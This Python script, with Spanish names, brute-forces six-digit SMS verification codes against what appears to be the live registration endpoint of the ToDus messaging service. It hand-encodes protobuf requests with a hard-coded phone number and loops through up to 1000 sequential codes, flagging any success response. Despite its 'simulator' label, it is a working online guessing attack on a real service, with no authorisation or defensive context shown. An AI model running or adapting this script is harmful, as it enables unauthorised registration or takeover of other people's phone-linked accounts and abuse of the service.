import http.client
import re

P = '5351891779'
T = 'x' * 150
HOST = 'auth.todus.cu'
PATH = '/v2/auth/users.register'
HEADERS = {
    'content-type': 'application/protobuf',
    'user-agent': 'ToDus 2.1.1 Auth',
}
TIMEOUT = 5
MAX_INTENTOS = 1000
LONGITUD = 6
INICIO = 0
FIN_ESPACIO = 999999

PATRON_VALIDO = re.compile(
    rb"(ok|valid|success|created|token|user|id)",
    re.IGNORECASE
)


def log(msg):
    print(msg, flush=True)


def construir_body(code: str) -> bytes:
    return (
        bytes([10, 10]) + P.encode()
        + bytes([18, 0x96, 1]) + T.encode()
        + bytes([26, len(code)]) + code.encode()
    )


def intentar(code: str):
    d = construir_body(code)
    c = http.client.HTTPSConnection(HOST, timeout=TIMEOUT)
    try:
        c.request('POST', PATH, body=d, headers=HEADERS)
        r = c.getresponse()
        body = r.read()
        return r.status, body
    finally:
        c.close()


def es_valido(status: int, body: bytes) -> bool:
    if status not in (200, 201):
        return False
    return bool(PATRON_VALIDO.search(body))


def bucle_secuencial(tope=MAX_INTENTOS):
    for intento in range(1, tope + 1):
        numero = INICIO + (intento - 1)
        if numero > FIN_ESPACIO:
            log(f"[!] Espacio agotado en intento #{intento}.")
            return None, intento - 1

        code = f"{numero:0{LONGITUD}d}"

        try:
            status, body = intentar(code)
        except Exception as e:
            log(f"[{intento:04d}] {code} -> error: {e}")
            continue

        if es_valido(status, body):
            log(f"[✓] Código válido en intento #{intento}: {code}")
            log(f"    status={status}")
            log(f"    body[:800]={body[:800].decode('utf-8','replace')}")
            return code, intento

        if intento == 1 or intento % 10 == 0:
            log(f"[{intento:04d}] {code} -> status={status} "
                f"body[:120]={body[:120].decode('utf-8','replace')!r}")

    log(f"\n[-] Tope alcanzado: {tope} intentos sin código válido.")
    log(f"    Último probado: {INICIO + tope - 1:06d}")
    return None, tope


def main():
    log("=== Simulador de 1000 intentos ===")
    log(f"Host   : {HOST}{PATH}")
    log(f"Phone  : {P}")
    log(f"Token  : {T[:8]}... (len={len(T)})")
    log(f"Rango  : 000000 -> {INICIO + MAX_INTENTOS - 1:06d}")
    log(f"Tope   : {MAX_INTENTOS} intentos\n")

    encontrado, intentos = bucle_secuencial(MAX_INTENTOS)

    log("\n--- Resumen ---")
    log(f"Intentos realizados : {intentos}")
    log(f"Código encontrado   : {encontrado or 'Ninguno'}")


if __name__ == "__main__":
    main()
